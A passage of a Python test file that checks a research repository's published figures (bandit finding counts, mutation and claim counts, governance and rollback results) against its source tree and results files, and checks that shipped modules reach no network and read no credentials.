def test_no_shipped_module_can_open_a_network_connection():
    """README: no network, no credentials.

    The measurements are pure computation over generated data, so the honest
    form of the claim is that the modules which produce a published figure
    cannot reach a network, and cannot acquire something that can.

    scripts/ is excluded deliberately and named here rather than silently.
    The scanners are Docker wrappers and do pull images, so they are not
    among the gates, and SAMPLE_RUN.md carries their output instead of
    results/.
    """
    scanned, offenders, _ = _scan_shipped_packages()
    assert scanned, "the scan walked no modules at all"
    assert not offenders, (
        "a module behind a published figure can reach the network: %s"
        % offenders)


def test_no_shipped_module_reads_an_environment_credential():
    """The other half of the same sentence."""
    scanned, _, offenders = _scan_shipped_packages()
    assert scanned, "the scan walked no modules at all"
    assert not offenders, (
        "a module behind a published figure reads the environment: %s"
        % offenders)


# --- the prose that ships to GitHub, which no gate read ------------------
def test_the_github_description_agrees_with_results():
    """The repository's GitHub blurb, re-derived from results/.

    This file is the first thing a reader of the project sees, and its
    figures are held to results/.

    The numbers are spelled as words there, so they are mapped rather than
    matched as digits. Every one of them is read out of results/, which is the
    same rule the README figures live under.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    words = {"one": 1, "two": 2, "three": 3, "four": 4,
             "five": 5, "six": 6, "seven": 7, "eight": 8}

    def count(token):
        """A figure written as a word or as digits, or None if it is neither."""
        return words.get(token.lower(), int(token) if token.isdigit() else None)
    text = (root / "GITHUB_DESCRIPTION.txt").read_text()

    gov = json.loads((root / "results" / "m5_governance.json").read_text())
    gov = gov.get("summary", gov)
    m = re.search(r"(\w+) of (\w+) paths reach a robot and (\w+) of those "
                  r"bypass the approval gate", text)
    assert m, "the sentence carrying the M5 figures is not in the description"
    reach, enumerated, bypass = (count(g) for g in m.groups())
    assert None not in (reach, enumerated, bypass), (
        "a figure in the description is neither a word this test knows nor a "
        "number: %s" % (m.groups(),))
    assert enumerated == gov["paths_enumerated"], (
        "the description says %s paths and results/ says %d"
        % (m.group(2), gov["paths_enumerated"]))
    assert reach == gov["paths_that_reach_the_fleet"], (
        "the description says %s reach a robot and results/ says %d"
        % (m.group(1), gov["paths_that_reach_the_fleet"]))
    assert bypass == (gov["paths_that_reach_the_fleet"]
                      - gov["of_those_gate_enforced"]), (
        "the description says %s bypass the gate and results/ says %d"
        % (m.group(3), gov["paths_that_reach_the_fleet"]
           - gov["of_those_gate_enforced"]))

    roll = json.loads((root / "results" / "m1_rollback.json").read_text())
    clock = roll["window_clock_frames"]
    assert "reverting took longer than detecting" in text, (
        "the description no longer makes the claim this checks")
    assert clock["converge"] > clock["detect"], (
        "the description says reverting took longer than detecting and the "
        "measurement says converge %d, detect %d"
        % (clock["converge"], clock["detect"]))


# --- the scanner figures, re-derived from the tree ----------------------
# hashlib offers twenty public names and this repository uses one. A weak
# hash added anywhere raises a bandit rule the count proxies below know
# nothing about, B324 at HIGH, which falsifies "none medium and none high"
# with every gate green. It is an allowlist and not a list of md5 and sha1,
# because that list would need another entry the next time.
_ALLOWED_HASHES = {"sha256"}


def test_no_module_uses_a_hash_the_measurements_do_not(monkeypatch):
    """A weak hash is a bandit rule CATEGORY the shape test cannot see.

    The counts below re-derive the rules that currently fire. A construct
    that raises a rule nobody has seen is invisible to them by construction,
    and the one that matters is a weak hash, because SECURITY.md's sentence
    is about severity and not about counts: "all low, none medium and none
    high".
    """
    offenders = _weak_hash_uses()
    assert not offenders, (
        "SECURITY.md says every bandit finding is low; a hash outside the "
        "measured set raises one that is not: %s" % offenders)


def _weak_hash_uses(root=_ROOT):
    """Each use of a hashlib name outside _ALLOWED_HASHES in the tree's
    Python, each read of hashlib as a value and each import of hmac,
    sorted."""
    skipped = {".venv", ".git"}
    offenders = []
    for path in sorted(root.rglob("*.py")):
        if any(part in skipped for part in path.parts):
            continue
        rel = str(path.relative_to(root))
        tree = ast.parse(path.read_text())
        # What each Name is bound to, not what it is spelled. `node.value.id ==
        # "hashlib"` is true of `hashlib.md5` and false of `import hashlib as
        # _h; _h.md5`, and the second is the same weak hash. An aliased md5
        # in scripts/ is outside the capability scan's reach and inside this
        # test's.
        bound = {}
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    base = alias.name.split(".")[0]
                    bound[alias.asname or base] = base
            elif isinstance(node, ast.ImportFrom) and node.module == "hashlib":
                # `from hashlib import md5` names no receiver at all.
                for alias in node.names:
                    if alias.name not in _ALLOWED_HASHES:
                        offenders.append("%s imports hashlib.%s"
                                         % (rel, alias.name))
        parents = {c: n for n in ast.walk(tree) for c in ast.iter_child_nodes(n)}
        for node in ast.walk(tree):
            if (isinstance(node, ast.Attribute)
                    and isinstance(node.value, ast.Name)
                    and bound.get(node.value.id) == "hashlib"
                    and node.attr not in _ALLOWED_HASHES):
                offenders.append("%s uses hashlib.%s" % (rel, node.attr))
            # hashlib handed on, to getattr or a name of its own, and hmac,
            # which takes its hash by name, choose a hash out of this sight.
            if (isinstance(node, ast.Name) and bound.get(node.id) == "hashlib"
                    and not isinstance(parents.get(node), ast.Attribute)):
                offenders.append("%s hands hashlib on" % rel)
        offenders += ["%s imports hmac" % rel for name, base in bound.items() if base == "hmac"]
    return sorted(set(offenders))


def _sample_run_blocks_without_their_command(capture):
    """The opening lines of the fenced blocks in a SAMPLE_RUN text that do
    not show a command as "$ <command>", and the number of blocks read."""
    blocks = re.findall(r"^```[a-z]*\n(.*?)^```", capture, flags=re.S | re.M)
    missing = []
    for block in blocks:
        first = block.split("\n", 1)[0]
        if not re.fullmatch(r"\$ \S.*", first):
            missing.append(first[:80])
    return missing, len(blocks)


def test_every_sample_run_block_opens_with_the_command_whose_output_it_is():
    """SAMPLE_RUN.md says every block is a command's own output; each fenced
    block opens with that command, as "$ <command>", before any output, and
    a block with its command line taken out is reported."""
    capture = (_ROOT / "SAMPLE_RUN.md").read_text()
    missing, read = _sample_run_blocks_without_their_command(capture)
    assert missing == [] and read >= 12, (missing, read)
    command = "$ PYTHONPATH=. python3 -m pytest tests/ -q\n"
    assert capture.count(command) == 1
    missing, _ = _sample_run_blocks_without_their_command(capture.replace(command, ""))
    assert len(missing) == 1, missing


def test_the_sample_run_capture_is_of_this_tree():
    """SAMPLE_RUN.md's figures are the tree's figures, or it is a stale capture.

    It is a capture of command output, so every figure in it is a figure of
    whatever tree it was taken from, and its own first paragraph says every
    block is that command's own output and that nothing was retyped. That
    sentence is a claim about the tree beside it, and a capture cannot notice
    when it stops describing the tree it sits in.

    The figures checked here are the ones a reader compares against the tree
    without running anything: the test count, the mutation count and the
    derived-figure count, each of which this suite can recount from source.
    The scanner totals are not checked here, because they need Docker, and a
    test that cannot run its own scanner would be asserting a number it took
    on trust. Bandit's figures have their own test below, which recounts
    them from the tree.
    """
    import importlib.util
    root = pathlib.Path(__file__).resolve().parent.parent
    capture = (root / "SAMPLE_RUN.md").read_text()

    spec = importlib.util.spec_from_file_location(
        "mutation_suite_capture", root / "scripts" / "mutation_suite.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    # The pytest count is not checked here, and is checked elsewhere:
    # `test_the_sample_run_pytest_count_is_the_count_this_suite_collects`
    # reads `request.session.testscollected`, which is the number the
    # collector actually produced, so it needs neither a subprocess nor a
    # count of `def test_` lines, the two costs that kept it out of this one.
    # Nothing here regenerates the repository's own published bandit figures:
    # a gate that changes the thing it measures is the wrong gate. The two
    # counts below are exactly derivable from source and are enough on their
    # own.
    entries = len(mod.MUTATIONS)
    # The prose line above the sweep, which states the same count in words
    # the sweep prints itself, is pinned to that printed count.
    stated = re.search(r"^(\d+) mutations, each with its own named test",
                       capture, re.M)
    assert stated, "SAMPLE_RUN.md no longer states the entry count in prose"
    assert int(stated.group(1)) == entries, (
        "SAMPLE_RUN.md's prose says %s mutations and the suite defines %d"
        % (stated.group(1), entries))

    m = re.search(r"^(\d+) of (\d+) caught", capture, re.M)
    assert m, "SAMPLE_RUN.md no longer shows a mutation sweep result"
    assert int(m.group(2)) == entries, (
        "SAMPLE_RUN.md shows a sweep over %s entries and the suite defines "
        "%d" % (m.group(2), entries))
    assert m.group(1) == m.group(2), (
        "the captured sweep did not catch every mutation: %s of %s"
        % (m.group(1), m.group(2)))

    # The scanner totals, which are a third copy of a pinned figure.
    # SECURITY.md's bandit numbers are re-derived from the tree by the test
    # below; this capture restates them, and a restatement nothing reads can
    # drift. They are held to SECURITY.md rather than recounted here, which
    # pins them to the tree transitively and needs no Docker.
    security = (root / "SECURITY.md").read_text()
    want = re.search(r"Bandit reports (\d+) findings, all low, none medium "
                     r"and none high\. (\d+) are B101", security)
    assert want, "SECURITY.md no longer states the bandit figures"
    got = re.search(r"Total issues by severity: low (\d+), medium 0, high 0",
                    capture)
    assert got, "SAMPLE_RUN.md no longer shows the bandit severity totals"
    assert got.group(1) == want.group(1), (
        "SAMPLE_RUN.md reports %s bandit findings and SECURITY.md reports %s; "
        "one of them was captured from a different tree"
        % (got.group(1), want.group(1)))
    got_b101 = re.search(r"By test: B101 x(\d+)", capture)
    assert got_b101, "SAMPLE_RUN.md no longer shows the per-test breakdown"
    assert got_b101.group(1) == want.group(2), (
        "SAMPLE_RUN.md reports B101 x%s and SECURITY.md reports %s are B101"
        % (got_b101.group(1), want.group(2)))

    figures = len(_load_script("check_readme_numbers").figures())
    m = re.search(r"checked (\d+) figures against README\.md", capture)
    assert m, "SAMPLE_RUN.md no longer shows the figure count"
    assert int(m.group(1)) == figures, (
        "SAMPLE_RUN.md was captured against %s figures and the deriver now "
        "checks %d" % (m.group(1), figures))


def _claim_table_problems(claims):
    """The lines of CLAIMS.md holding a "|" that are not a table's header,
    its separator, or a row whose last cell is a backticked test name; and
    any line without a "|" between a separator and the next blank line,
    which GFM renders as one more row of that table; and a "|" line outside
    a table (after a blank line, before any separator), which a comment, a
    fence or a stray line would otherwise hide from the reader."""
    head, rule = "| Claim | Test |", "| --- | --- |"
    bad, in_table = [], False
    for line in claims.split("\n"):
        if line == rule:
            in_table = True
        elif not line.strip(" \t"):
            in_table = False
        elif "|" not in line and in_table:
            bad.append(line)
            continue
        elif line != head and "|" in line and not in_table:
            bad.append(line)
            continue
        if "|" not in line or line in (head, rule):
            continue
        cells = line.split(" | ")
        if not (line.startswith("| ") and line.endswith(" |") and len(cells) >= 2
                and re.match(r"`(?:tests/[\w/]+\.py::)?test_\w+`", cells[-1])):
            bad.append(line)
    if claims.count(head) != 3 or claims.count(rule) != 3:
        bad.append("not three tables, each with one header and one separator")
    return bad


def test_the_readmes_claim_counts_are_the_rows_claims_md_has():
    """The README's claim counts are the rows CLAIMS.md has.

    A count in prose is a claim nobody re-derives unless something does,
    the same shape as the deriver's own figure count and the bandit `loc`
    figure. The split is by table, so the three subtotals are checked and not
    just the total: a row moving between tables would leave the total right.
    Every line of CLAIMS.md holding a "|" is a table's header, its separator,
    or a row whose last cell names the test that holds it, and no line
    without one sits inside a table, so a row naming no test, a row without
    its leading pipe, or a line GFM continues a table with cannot sit
    uncounted.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    claims = (root / "CLAIMS.md").read_text()
    assert _claim_table_problems(claims) == []
    first = next(l for l in claims.split("\n") if l.startswith("| ") and "test_" in l)
    for added in ("| A claim no test holds | none |\n",
                  "A claim written without its leading pipe | `tests/test_experiments.py::test_x` |\n",
                  "| A claim whose test is named outside its last cell `test_x` | prose |\n"):
        assert _claim_table_problems(claims + added), added
        inside = claims.replace(first + "\n", first + "\n" + added, 1)
        assert inside != claims and _claim_table_problems(inside) == [added.rstrip("\n")], added
    for after in ("A claim with no pipe straight after a row", "    an indented line after a row"):
        seeded = claims.replace(first + "\n", first + "\n" + after + "\n", 1)
        assert seeded != claims and _claim_table_problems(seeded) == [after], after
    row = "| A hidden claim | `tests/test_experiments.py::test_x` |"
    for block in ("<!--\n%s\n-->" % row, "```\n%s\n```" % row, row):
        seeded = claims.rstrip("\n") + "\n\n" + block + "\n"
        assert _claim_table_problems(seeded), block
        assert _load_script("check_readme_numbers").claim_counts(seeded) == \
            _load_script("check_readme_numbers").claim_counts(claims), block
    readme = (root / "README.md").read_text()

    heads = ["## Claims backed by tests",
             "## Claims that needed a state where they had content",
             "## Claims the measurement layer makes about itself"]
    bounds = [claims.index(h) for h in heads]
    assert bounds == sorted(bounds), "CLAIMS.md's tables are out of order"
    spans = list(zip(bounds, bounds[1:] + [len(claims)]))
    def own_counts(text):
        cut = [text.index(h) for h in heads]
        parts = list(zip(cut, cut[1:] + [len(text)]))
        per = [len([l for l in text[a:b].split("\n") if l.startswith("|") and "test_" in l])
               for a, b in parts]
        return [len([l for l in text.split("\n") if l.startswith("|") and "test_" in l])] + per

    total, *counts = own_counts(claims)
    assert sum(counts) == total, (counts, total)
    deriver = _load_script("check_readme_numbers").claim_counts
    assert deriver(claims) == [total] + counts
    seeded = claims.replace(first, first.replace(" | ", "\u2028 | ", 1), 1)
    assert seeded != claims and deriver(seeded) == own_counts(seeded) == [total] + counts, (
        "a line separator inside a row")

    m = re.search(r"(\d+)\s+claims,\s+each\s+naming\s+the\s+test\s+that\s+"
                  r"holds\s+it.*?(\d+)\s+backed\s+by\s+tests\s+directly,\s+"
                  r"(\d+)\s+that\s+needed\s+a\s+state\s+in\s+which\s+they\s+had\s+"
                  r"content,\s+and\s+(\d+)\s+the\s+measurement\s+layer\s+makes",
                  readme, re.S)
    assert m, ("README no longer states the claim counts; if that sentence "
               "moved, move this test with it")
    stated = [int(g) for g in m.groups()]
    assert stated[0] == total, (
        "README says %d claims and CLAIMS.md has %d" % (stated[0], total))
    assert stated[1:] == counts, (
        "README says the three tables hold %r and they hold %r"
        % (stated[1:], counts))

    # The cross-file sentence. CLAIMS.md explains its three-way split by
    # saying how many rows of the FIRST table name a test in
    # tests/test_experiments.py, the number that makes "the split is by
    # subject and not by file" concrete, and that count is re-derived here.
    first = claims[spans[0][0]:spans[0][1]]
    in_experiments = len([l for l in first.splitlines()
                          if l.startswith("|") and "test_experiments.py" in l])
    word = {17: "Seventeen", 18: "Eighteen", 19: "Nineteen", 20: "Twenty",
            21: "Twenty-one", 22: "Twenty-two", 23: "Twenty-three",
            24: "Twenty-four", 25: "Twenty-five"}.get(in_experiments)
    assert word is not None, (
        "no spelling for %d rows; add one rather than letting the check go "
        "quiet" % in_experiments)
    stated_word = re.findall(r"([\w-]+)\s+rows\s+in\s+the\s+first\s+table", claims)
    assert stated_word, "CLAIMS.md no longer states that cross-file count"
    assert set(stated_word) == {word}, (
        "CLAIMS.md says %r rows of the first table name a test in "
        "tests/test_experiments.py and %d do"
        % (sorted(set(stated_word)), in_experiments))

    # The rows are gone from the README, as the move intended.
    left = [l for l in readme.splitlines()
            if l.startswith("|") and "test_" in l]
    assert not left, (
        "%d claim row(s) are still in README.md: %r" % (len(left), left[:2]))


def test_the_readmes_entry_count_is_the_number_of_entries_there_are():
    """A count in prose is a claim nobody re-derives unless something does.

    README's "Verify this in about ten minutes" section tells a reader the sweep
    requires a named test to go red "for each of N edits". SAMPLE_RUN's sweep
    block is held to `len(MUTATIONS)`; this sentence is held to it too, so the
    prose cannot sit at a different count from the sweep it describes.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    readme = (root / "README.md").read_text()
    entries = len(_load_script("mutation_suite").MUTATIONS)
    m = re.search(r"test to go red for each of (\d+) edits", readme)
    assert m, ("README no longer states how many edits the sweep makes; if "
               "that sentence moved, move this test with it")
    assert int(m.group(1)) == entries, (
        "README says the sweep makes %s edits and scripts/mutation_suite.py "
        "defines %d" % (m.group(1), entries))


def test_the_published_loc_is_the_size_of_the_tree_it_claims_to_be():
    """`loc` is re-derived from the tree, like every other bandit figure.

    Every other number in the reading is recounted against the tree by the
    test below: B101 per `assert`, B311 per `random` call, and so on. `loc`
    is bandit's own `metrics._totals.loc`; it is reproducible without the
    image, so a count that only moves when somebody re-runs Docker is not
    left to go stale.

    The rule bandit uses, and it is simple enough to state: a line counts if
    it has non-whitespace on it and does not START with `#`. Files under
    `.venv` and `.git` are excluded, which is exactly what the pinned run
    passes as `-x /src/.venv,/src/.git`.
    This is a proxy and it says so. Bandit remains the authority; if the two
    ever disagree the tool is right and this test is the thing to fix. What it
    buys is that the published figure cannot drift silently between runs of a
    scanner that needs Docker.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    reading = json.loads((root / "security" / "bandit_reading.json").read_text())
    reading = reading.get("reading", reading)

    skipped = {".venv", ".git"}
    counted = 0
    files = 0
    for path in sorted(root.rglob("*.py")):
        if set(path.parts) & skipped:
            continue
        files += 1
        for line in path.read_text(encoding="utf-8",
                                   errors="replace").splitlines():
            stripped = line.strip()
            if stripped and not stripped.startswith("#"):
                counted += 1

    assert files, "no Python file was counted, so this test examined nothing"
    assert reading.get("loc") == counted, (
        "security/bandit_reading.json publishes loc=%s and this tree has %d "
        "countable lines across %d Python files. The reading is of a "
        "different tree: re-run the pinned image and scripts/capture_bandit.py."
        % (reading.get("loc"), counted, files))

    capture = (root / "SAMPLE_RUN.md").read_text()
    m = re.search(r"^(\d+) lines of code scanned\.$", capture, re.M)
    assert m, "SAMPLE_RUN.md no longer shows a bandit loc line"
    assert int(m.group(1)) == counted, (
        "SAMPLE_RUN.md publishes %s lines of code scanned and the tree has %d"
        % (m.group(1), counted))


def test_the_published_bandit_figures_are_the_shape_of_the_tree():
    """SECURITY.md's bandit paragraph, checked as far as Python can check it.

    Bandit needs Docker, so it is not one of the gates, and its counts sit in
    SECURITY.md as prose. One `assert` added to shipped code moves the
    published total by one and falsifies the words beside it, "the use of
    `assert` in the test suite".

    Every one of these figures is a count of a thing in the tree, so each is
    countable in the standard library without pulling an image. B101 is one
    finding per `assert`; B311 one per call on the `random` module; B404 one
    per `import subprocess` or `from subprocess import ...`; B603 one per call
    on the `subprocess` module or through a name bound from it; and B607 the
    subset of those whose executable is named without a path. The proxies are
    not assumed to match the tool: measured against the pinned image they
    reproduce every count and every file and line, so they are trusted here.
    Bandit remains the authority; this is what can be checked between runs of
    it.

    What it does not check is that bandit still applies these rules the same
    way, and SECURITY.md says so and does not imply a check that does not
    exist.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    # EXACTLY what the pinned bandit run excludes, `-x /src/.venv,/src/.git`.
    # A third entry here would make the counter and the tool disagree the
    # first time a .py file appeared under it.
    skipped = {".venv", ".git"}
    asserts, randoms, subp_imports, subp_calls, partials = [], 0, 0, 0, 0
    sources = {}
    # Names bound from the random module, per file, so a call through an
    # alias counts the same as random.uniform(...) does.
    aliased = {}
    subp_aliased = {}
    for path in sorted(pathlib.Path(__file__).resolve().parent.parent
                       .rglob("*.py")):
        if any(part in {".venv", ".git"} for part in path.parts):
            continue
        rel_early = str(path.relative_to(
            pathlib.Path(__file__).resolve().parent.parent))
        for node in ast.walk(ast.parse(path.read_text())):
            if isinstance(node, ast.ImportFrom) \
                    and (node.module or "").split(".")[0] == "random":
                aliased.setdefault(rel_early, set()).update(
                    a.asname or a.name for a in node.names)
            # The same holds for subprocess. `from subprocess import run as
            # X` is an ImportFrom, so it is a B404 here, and `X(...)` is a
            # B603, because bandit resolves the import and raises both.
            elif isinstance(node, ast.ImportFrom) \
                    and (node.module or "").split(".")[0] == "subprocess":
                subp_aliased.setdefault(rel_early, set()).update(
                    a.asname or a.name for a in node.names)
    for path in sorted(root.rglob("*.py")):
        if any(part in skipped for part in path.parts):
            continue
        rel = str(path.relative_to(root))
        body = path.read_text()
        sources[rel] = body
        for node in ast.walk(ast.parse(body)):
            if isinstance(node, ast.Assert):
                asserts.append(rel)
            elif isinstance(node, ast.Import):
                for alias in node.names:
                    if alias.name.split(".")[0] == "subprocess":
                        subp_imports += 1
            elif (isinstance(node, ast.ImportFrom)
                  and (node.module or "").split(".")[0] == "subprocess"):
                # bandit raises B404 for this spelling too.
                subp_imports += 1
            elif (isinstance(node, ast.Call)
                  and isinstance(node.func, ast.Name)
                  and node.func.id in subp_aliased.get(rel, ())):
                subp_calls += 1
                if node.args and isinstance(node.args[0], ast.List) \
                        and node.args[0].elts:
                    first = node.args[0].elts[0]
                    if isinstance(first, ast.Constant) \
                            and isinstance(first.value, str) \
                            and "/" not in first.value:
                        partials += 1
            elif (isinstance(node, ast.Call)
                  and isinstance(node.func, ast.Name)
                  and node.func.id in aliased.get(rel, ())):
                # `from random import random as _r` then `_r()`. Bandit
                # resolves the import and raises B311; a counter that only
                # looks for an Attribute on `random` does not.
                randoms += 1
            elif (isinstance(node, ast.Call)
                  and isinstance(node.func, ast.Attribute)
                  and isinstance(node.func.value, ast.Name)):
                receiver = node.func.value.id
                if receiver == "random":
                    randoms += 1
                elif receiver == "subprocess":
                    subp_calls += 1
                    if node.args and isinstance(node.args[0], ast.List) \
                            and node.args[0].elts:
                        first = node.args[0].elts[0]
                        if isinstance(first, ast.Constant) \
                                and isinstance(first.value, str) \
                                and "/" not in first.value:
                            partials += 1
    assert asserts, "no assert statements were found at all"
    # A `# nosec` comment is invisible to an AST and decisive to bandit: it
    # suppresses the finding on its line, so the tool would report one fewer
    # while every count above stays exactly the same. There are none in the
    # tree, and one appearing has to move the prose rather than silently
    # unbalance it.
    # TOKENIZED, not grepped. This file names the marker in a comment and in
    # an assertion message, and a textual search flags the very test that
    # defines the rule. A COMMENT token is the only thing bandit honors.
    suppressed = set()
    for rel, body in sources.items():
        try:
            tokens = list(tokenize.generate_tokens(io.StringIO(body).readline))
        except (tokenize.TokenError, IndentationError, SyntaxError):
            continue
        for tok in tokens:
            if tok.type == tokenize.COMMENT \
                    and re.search(r"#\s*nosec\b", tok.string) \
                    and tok.line[:tok.start[1]].strip():
                suppressed.add(rel)
    suppressed = sorted(suppressed)
    assert not suppressed, (
        "a `# nosec` comment suppresses a bandit finding that these counts "
        "cannot see, so the published figures would be one too many: %s"
        % suppressed)

    # Flattened, because these sentences wrap and a figure that moved across
    # a line break would read as a missing figure rather than a stale one.
    security = re.sub(r"\s+", " ", (root / "SECURITY.md").read_text())
    words = {"one": 1, "two": 2, "three": 3, "four": 4, "five": 5, "six": 6,
             "seven": 7, "eight": 8, "nine": 9, "ten": 10}

    def figure(pattern, label):
        m = re.search(pattern, security)
        assert m, "SECURITY.md no longer states the %s figure" % label
        token = m.group(1)
        value = words.get(token.lower(), int(token) if token.isdigit() else None)
        assert value is not None, (
            "the %s figure is neither a word this test knows nor a number: %r"
            % (label, token))
        return value

    total = figure(r"Bandit reports (\d+) findings", "total")
    b101 = figure(r"(\d+) are B101", "B101")
    others = figure(r"The other (\d+) are not asserts", "non-assert")
    b311 = figure(r"(\w+) are B311", "B311")
    b603 = figure(r"(\w+) are B603 with (?:\w+) B404", "B603")
    b404 = figure(r"(?:\w+) are B603 with (\w+) B404", "B404")
    # `(?:is|are)`, because the figure crosses from singular to plural. A
    # pattern that encodes the grammar of one particular count stops matching
    # when the count moves, and then reports "SECURITY.md no longer states the
    # B607 figure", a claim about the document and not about the number that
    # changed.
    b607 = figure(r"(\w+) (?:is|are) B607", "B607")

    measured = {"B101": (b101, len(asserts)), "B311": (b311, randoms),
                "B404": (b404, subp_imports), "B603": (b603, subp_calls),
                "B607": (b607, partials)}
    for rule, (published, counted) in sorted(measured.items()):
        assert published == counted, (
            "SECURITY.md publishes %d %s findings and the tree holds %d"
            % (published, rule, counted))
    assert b101 + others == total, (
        "SECURITY.md itemizes %d + %d findings and totals them as %d"
        % (b101, others, total))
    assert b311 + b404 + b603 + b607 == others, (
        "the non-assert rules sum to %d and SECURITY.md calls them %d"
        % (b311 + b404 + b603 + b607, others))
    outside = sorted({f for f in asserts if not f.startswith("tests/")})
    assert not outside, (
        "SECURITY.md calls these findings the use of assert in the test "
        "suite, and these are not in the test suite: %s" % outside)


# --- rows that call their helpers instead of agreeing with them ---------
#
# consistency_problems() cross-derives every summary field it can from the
# rows beneath it, and the mutation suite defends the helpers. Neither can see
# a row whose fields are typed constants that happen to match what the helpers
# would have returned. These three break the thing being measured and require
# the published row to move.
def test_m3_the_combined_attacker_row_reads_the_self_check(monkeypatch):
    """Breaking self_check must change the row that reports it."""
    weights, rec, _, _ = common.build()
    honest = m3.combined_attacker(rec, weights)
    assert honest["self_check_detected"] is False, (
        "the fixture no longer reproduces the published 0 of 4 row"
    )
    monkeypatch.setattr(m3.lineage, "self_check",
                        lambda record: (False, "caught"))
    caught = m3.combined_attacker(rec, weights)
    assert caught["self_check_detected"] is True, (
        "the row does not read self_check, so deleting the check leaves the "
        "published value unmoved")


def test_m4_the_mismatch_row_reads_the_manifest(monkeypatch):
    """Breaking manifest comparison must change the row that reports it.

    THE MEMO IN common.build must be cleared first. The record's manifest is
    written when the model is built, so against a warm cache the record keeps
    a real manifest while the rebuild gets the patched one, the two differ,
    and the row reports a mismatch for a reason that has nothing to do with
    what is being tested.
    """
    monkeypatch.setattr(common, "_BUILT", {})
    monkeypatch.setattr(m4.scenes, "manifest",
                        lambda rows: "same-for-everything")
    row = m4.measure(0.40)
    assert row["manifest_only"]["manifest_mismatch_detected"] is False, (
        "the row reports a mismatch when every manifest is identical, so it "
        "is not comparing manifests")


def test_m5_the_direct_write_row_reads_the_audit_log(monkeypatch):
    """A write that skipped the log must change the PUBLISHED row.

    Asserting the helper here would prove nothing: the helper was never the
    problem. The row is what a reader sees, and a row of typed constants
    agrees with the helpers without consulting them. So this breaks the
    write, runs the experiment, and requires the row to move.
    """
    def row_of(result):
        return [p for p in result["paths"]
                if p["path"] == "direct write to pointer"][0]

    honest = row_of(m5.run())
    assert honest["audit_recorded"] is True and honest["audit_entries"] == 1

    reg, _ = common.new_registry()
    monkeypatch.setattr(type(reg), "direct_write",
                        lambda self, clock, v: setattr(self, "desired", v))
    silent = row_of(m5.run())
    assert silent["audit_recorded"] is False, (
        "a write that never touched the log still reads as audited, so the "
        "row is not reading the log")
    assert silent["audit_entries"] == 0


# --- the null deploy -----------------------------------------------------
def test_m2_the_null_deploy_ships_the_baseline_weights_not_just_its_metrics(
        monkeypatch):
    """The false alarm rate is only a rate if the null deploy was null.

    The row records person_recall_drop, which is read from the metrics dict
    and stays the baseline's whatever weights are handed to the fleet. A
    different model can therefore be deployed through the null case with the
    reported drop still 0.0, and "zero alerts in 48 trials" then describes a
    deploy that changed something. The identity of the deployed model is
    recorded from the weights themselves, and this asserts it.
    """
    monkeypatch.setattr(m2, "FRACTIONS", (0.0, 0.40))
    monkeypatch.setattr(m2, "FLEETS", (2,))
    monkeypatch.setattr(m2, "TRIALS", 1)
    monkeypatch.setattr(m2, "RESEEDS", (50000,))
    result = m2.run()

    baseline = trainer_model.artifact_sha(common.build()[0])
    null = [r for r in result["rows"] if not r["is_real_regression"]]
    real = [r for r in result["rows"] if r["is_real_regression"]]
    assert null and real

    assert {r["candidate_sha"] for r in null} == {baseline}, (
        "the null deploy shipped something other than the baseline model, "
        "so its alerts are not false alarms")
    assert all(r["candidate_sha"] != baseline for r in real), (
        "a corrupted deploy records the baseline model, so the row is not "
        "reading the weights that were handed to the fleet")
    assert result["null_deploy_is_the_baseline_model"] is True


def test_m2_the_published_null_deploy_flag_is_true_on_the_shipped_run():
    """The flag, read from the file the README is derived from."""
    data = json.loads((pathlib.Path(__file__).resolve().parent.parent
                       / "results" / "m2_monitoring.json").read_text())
    assert data["null_deploy_is_the_baseline_model"] is True, (
        "the published false alarm rate was measured on a deploy that "
        "changed the model")
    baseline_rows = [r for r in data["rows"] if not r["is_real_regression"]]
    assert baseline_rows, "no null rows in the published result"
    assert len({r["candidate_sha"] for r in baseline_rows}) == 1, (
        "the null rows did not all deploy the same model")


# --- what the lineage code hash actually covers --------------------------
def test_the_lineage_docstring_names_the_links_the_tuple_actually_holds():
    """Prose that lists a tuple's contents is a claim about that tuple.

    The module docstring enumerates five links in words, and those words are
    compared to LINKS: the tuple holds `artifact_sha`, so a docstring saying
    "trainer seed" would tell a reader the record pins the seed that picks the
    data when it pins a hash of the trained artifact instead.

    Matching is scoped to the enumerating sentence, and without that scope
    this test would be no evidence. The word "artifact" also appears in the
    next sentence, "a hash of the trained artifact", and "code" and "config"
    appear in ordinary prose below, so a search of the whole docstring would
    stay green with the wrong enumeration re-planted. The enumeration is one
    sentence; that sentence is what is read.
    """
    doc = (lineage.__doc__ or "").lower()
    opener = "five links."
    assert opener in doc, (
        "registry/lineage.py's docstring no longer opens its enumeration with "
        "%r, so this test cannot find the sentence it is supposed to read"
        % opener)
    after = doc[doc.index(opener) + len(opener):]
    sentence = after.split(".")[0]
    assert sentence.strip(), "the enumerating sentence is empty"
    missing = [link for link in lineage.LINKS
               if link[:-4].replace("_", " ") not in sentence
               and link.replace("_", " ") not in sentence]
    assert not missing, (
        "registry/lineage.py's docstring enumerates the links in words and "
        "does not name %s, so the prose and LINKS disagree" % ", ".join(missing))
    # The Name that would be wrong must be absent. A present-assertion is
    # satisfied by prose that ALSO says something false beside it: the
    # enumeration could name artifact AND seed. The record does not pin a
    # trainer seed.
    assert "trainer seed" not in sentence, (
        "the enumeration calls a link the trainer seed; LINKS holds "
        "artifact_sha, and the seeds are covered by the code hash")


@contextlib.contextmanager
def _edited_in_place(path, appended):
    """Edit a SHIPPED file and get it back through a signal, not just a `finally`.

    This test edits the repository it is testing, which is the only way to ask
    whether the code hash covers a file. Asserting the tuple would pass on any
    tuple. The restore is not left to a `finally` alone: Python's default
    disposition for SIGTERM terminates the process immediately, running no
    `finally`, no `atexit` and no `__exit__`, and SIGKILL cannot be caught at
    all. A pytest run stopped by a harness timeout or an OOM kill in the
    middle of this loop would leave `# touched by a test` appended to
    trainer/model.py.

    Ctrl-C is not the case this covers: SIGINT raises KeyboardInterrupt,
    which is an exception, so the `finally` always runs for it. The handler
    that follows is for the signals that are not exceptions.
    """
    original = path.read_bytes()

    def restore_and_reraise(signum, _frame):
        path.write_bytes(original)
        signal.signal(signum, signal.SIG_DFL)
        signal.raise_signal(signum)

